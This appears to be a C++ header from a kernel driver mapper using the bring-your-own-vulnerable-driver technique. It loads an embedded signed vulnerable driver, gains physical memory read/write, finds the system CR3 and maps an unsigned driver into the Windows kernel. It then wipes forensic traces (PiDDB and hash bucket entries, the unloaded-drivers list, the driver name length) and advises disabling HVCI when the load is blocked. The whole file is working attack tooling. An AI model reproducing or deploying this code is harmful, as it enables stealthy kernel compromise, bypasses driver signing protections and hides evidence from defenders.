#pragma once
#include "VulnDriverBytes.h"

#define VULN_DRIVER_BYTES VulnDriverBytes
#define VULN_DRIVER_SIZE  sizeof(VulnDriverBytes)
#include "ServiceLoader.h"
#include "PhysicalMemory.h"
#include "PageTableWalker.h"
#include "KernelMapper.h"
#include "TraceCleaner.h"
#include <functional>
#include <winternl.h>
#include <winioctl.h>

#ifndef FILE_ANY_ACCESS
#define FILE_ANY_ACCESS 0
#endif

namespace Byovd {

using LogFn = std::function<void(const wchar_t*)>;
static LogFn g_log = [](const wchar_t*) {};
void SetLog(LogFn fn) {
    g_log = fn;
    KMapper::SetLog(fn);
}

static SvcLoader::DriverService* g_activeSvc = nullptr;

void CrashCleanup() {
    auto* svc = g_activeSvc;
    if (svc) {
        g_activeSvc = nullptr;
        svc->Unload();
    }
}

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX {
    PVOID Object;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR HandleValue;
    ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX;

typedef struct _SYSTEM_HANDLE_INFORMATION_EX {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX Handles[1];
} SYSTEM_HANDLE_INFORMATION_EX;

constexpr ULONG SystemExtendedHandleInformation = 64;

constexpr uint64_t OFF_DEVOBJ_DRVOBJ   = 0x8;
constexpr uint64_t OFF_DRVOBJ_DRVSECT  = 0x28;
constexpr uint64_t OFF_LDR_BASEDLLNAME = 0x58;

class Mapper {
public:
    static bool IsDriverAlreadyLoaded() {
        HANDLE h = CreateFileW(L"\\\\.\\WNBIOS",
            FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != nullptr && h != INVALID_HANDLE_VALUE) {
            CloseHandle(h);
            return true;
        }
        return false;
    }

    static bool ClearMmUnloadedDrivers(PTWalk::PageTableWalker& walker) {
        HANDLE hDev = CreateFileW(L"\\\\.\\WNBIOS",
            FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hDev == INVALID_HANDLE_VALUE) {
            g_log(L"[!] cant reopen device for trace clear");
            return false;
        }

        DWORD pid = GetCurrentProcessId();
        ULONG bufSize = 1024 * 1024;
        std::unique_ptr<uint8_t[]> buf;
        NTSTATUS status;
        auto NtQuerySysInfo = reinterpret_cast<decltype(&NtQuerySystemInformation)>(
            GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation"));
        if (!NtQuerySysInfo) {
            CloseHandle(hDev);
            return false;
        }

        do {
            bufSize *= 2;
            buf = std::make_unique<uint8_t[]>(bufSize);
            status = NtQuerySysInfo(
                static_cast<SYSTEM_INFORMATION_CLASS>(SystemExtendedHandleInformation),
                buf.get(), bufSize, nullptr);
        } while (status == 0xC0000004 && bufSize < 64 * 1024 * 1024);

        if (status != 0) {
            CloseHandle(hDev);
            return false;
        }

        auto* info = reinterpret_cast<SYSTEM_HANDLE_INFORMATION_EX*>(buf.get());
        uint64_t kernelObject = 0;
        for (ULONG_PTR i = 0; i < info->NumberOfHandles; i++) {
            auto& h = info->Handles[i];
            if (h.UniqueProcessId == pid &&
                h.HandleValue == reinterpret_cast<ULONG_PTR>(hDev)) {
                kernelObject = reinterpret_cast<uint64_t>(h.Object);
                break;
            }
        }

        CloseHandle(hDev);
        buf.reset();

        if (!kernelObject) {
            g_log(L"[!] kernel object not found");
            return false;
        }

        // FILE_OBJECT -> DeviceObject (+0x8) -> DriverObject -> DriverSection -> BaseDllName.Length
        uint64_t deviceObject = 0;
        if (!walker.ReadVirtual(kernelObject + 0x8, &deviceObject, sizeof(deviceObject)) || !deviceObject)
            return false;

        uint64_t driverObject = 0;
        if (!walker.ReadVirtual(deviceObject + OFF_DEVOBJ_DRVOBJ, &driverObject, sizeof(driverObject)) || !driverObject)
            return false;

        uint64_t driverSection = 0;
        if (!walker.ReadVirtual(driverObject + OFF_DRVOBJ_DRVSECT, &driverSection, sizeof(driverSection)) || !driverSection)
            return false;

        USHORT zero = 0;
        if (!walker.WriteVirtual(driverSection + OFF_LDR_BASEDLLNAME, &zero, sizeof(zero))) {
            g_log(L"[!] cant zero BaseDllName.Length");
            return false;
        }

        g_log(L"[+] traces cleared");
        return true;
    }

    static bool MapDriver(const uint8_t* driverBytes, size_t driverLen) {
        if (IsDriverAlreadyLoaded()) {
            g_log(L"[-] device already open, reboot if previous run crashed");
            return false;
        }

        g_log(L"[*] loading signed driver...");
        SvcLoader::DriverService svc;
        if (!svc.Load(VULN_DRIVER_BYTES, VULN_DRIVER_SIZE)) {
            DWORD err = GetLastError();
            wchar_t buf[128];
            wsprintfW(buf, L"[-] service load failed (0x%X)", err);
            g_log(buf);
            if (err == 577 || err == ERROR_INVALID_IMAGE_HASH)
                g_log(L"    blocked, disable HVCI + reboot");
            return false;
        }
        g_log(L"[+] byovd loaded");
        g_activeSvc = &svc;

        g_log(L"[*] opening phys mem...");
        PhysMem::PhysicalMemoryRW phys;
        phys.SetLog(+[](const wchar_t* msg) { g_log(msg); });
        if (!phys.Open()) {
            g_log(L"[-] cant open device");
            g_activeSvc = nullptr;
            svc.Unload();
            return false;
        }
        g_log(L"[+] phys r/w ready");

        g_log(L"[*] finding CR3 (full scan, MZ-validated)...");
        KMapper::ByovdMapper mapper(phys);

        uint64_t ntBase = KMapper::FindNtoskrnlBaseUsermode();
        PTWalk::g_crLog = [](const wchar_t* m) { g_log(m); };
        // driver is loaded + ZwMapViewOfSection phys is open, full scan is safe
        // safeOnly=false: method 0 validates CR3 via MZ walk, falls through to
        // PML4/self-ref/EPROCESS brute if the PROCESSOR_START_BLOCK CR3 is stale
        uint64_t cr3 = PTWalk::FindSystemCR3(phys, ntBase, 0, false);
        PTWalk::g_crLog = nullptr;

        if (cr3) {
            wchar_t buf[128];
            wsprintfW(buf, L"[+] CR3: 0x%I64X", cr3);
            g_log(buf);
        } else {
            g_log(L"[-] CR3 not found, mapping will fail");
            g_activeSvc = nullptr;
            phys.Close();
            svc.Unload();
            return false;
        }

        mapper.GetWalker().SetCR3(cr3);
        uint64_t base = mapper.MapDriver(driverBytes, driverLen);

        if (base) {
            wchar_t buf[128];
            wsprintfW(buf, L"[+] mapped at 0x%I64X", base);
            g_log(buf);
        } else {
            g_log(L"[-] mapping failed");
        }

        g_log(L"[*] clearing traces...");

        std::wstring drvPath = svc.GetPath();
        const wchar_t* drvFile = drvPath.c_str();
        const wchar_t* slash = wcsrchr(drvFile, L'\\');
        if (slash) drvFile = slash + 1;

        Trace::g_log = g_log;
        // clean PiDDB/HashBucket while BYOVD is still loaded (entries present in tables)
        Trace::CleanAll(mapper.GetWalker(), mapper.GetNtBase(), drvFile);

        // unloaded drivers list cleaned after, since unload hasn't happened yet
        ClearMmUnloadedDrivers(mapper.GetWalker());

        g_log(L"[*] unloading byovd...");
        g_activeSvc = nullptr;
        phys.Close();
        svc.Unload();
        g_log(L"[+] done");

        return base != 0;
    }
};

} // namespace Byovd
